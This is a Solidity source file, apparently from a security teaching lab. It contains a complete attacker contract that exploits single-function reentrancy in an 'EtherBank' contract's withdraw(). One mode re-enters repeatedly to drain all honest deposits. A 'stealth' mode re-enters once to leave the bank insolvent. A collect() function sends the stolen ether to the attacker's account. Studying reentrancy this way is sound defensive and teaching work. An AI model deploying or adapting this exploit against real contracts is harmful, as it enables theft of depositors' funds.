// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

/// @notice Minimal interface shared by EtherBank and EtherBankFixed, so the same
///         attacker runs unchanged against the vulnerable and the fixed contract.
interface IEtherBank {
    function deposit() external payable;
    function withdraw() external;
    function balances(address user) external view returns (uint256);
}

/// @title EtherBankAttacker
/// @author Hilmi Ouelhazi (EtherShield, pair 1)
/// @notice Exploits single-function reentrancy in EtherBank.withdraw().
///         Two attacks:
///         1. attackDrain()   - re-enter withdraw() until the bank cannot pay a full
///                              stake any more: steals every honest deposit.
///         2. attackStealth() - re-enter exactly once: takes 2x the stake. The bank
///                              looks normal, but it now owes more than it holds, so
///                              the last honest user to withdraw is locked out.
/// @dev Lab use on a local network (Remix VM) only.
contract EtherBankAttacker {
    IEtherBank public immutable bank;
    address public immutable owner;

    uint256 public stake;         // amount deposited, paid back on every re-entry
    uint256 public maxReentries;  // extra withdraw() calls allowed in this attack
    uint256 public reentries;     // extra withdraw() calls made so far

    modifier onlyOwner() {
        require(msg.sender == owner, "not owner");
        _;
    }

    constructor(address bank_) {
        bank = IEtherBank(bank_);
        owner = msg.sender;
    }

    /// @notice Attack 1: full drain.
    function attackDrain() external payable onlyOwner {
        _attack(type(uint256).max);
    }

    /// @notice Attack 2: single re-entry, leaves the bank insolvent.
    function attackStealth() external payable onlyOwner {
        _attack(1);
    }

    function _attack(uint256 maxReentries_) internal {
        require(msg.value > 0, "send a stake");
        stake = msg.value;
        maxReentries = maxReentries_;
        reentries = 0;

        bank.deposit{value: msg.value}();
        bank.withdraw(); // first, legitimate-looking withdraw: receive() takes over
    }

    /// @dev The bank's withdraw() lands here before it clears our balance.
    receive() external payable {
        if (msg.sender != address(bank)) return;
        if (reentries < maxReentries && address(bank).balance >= stake) {
            reentries++;
            bank.withdraw(); // re-enter: our balance is still `stake`
        }
    }

    /// @notice Send the stolen ETH to the attacker's EOA.
    function collect() external onlyOwner {
        (bool ok, ) = payable(owner).call{value: address(this).balance}("");
        require(ok, "collect failed");
    }
}
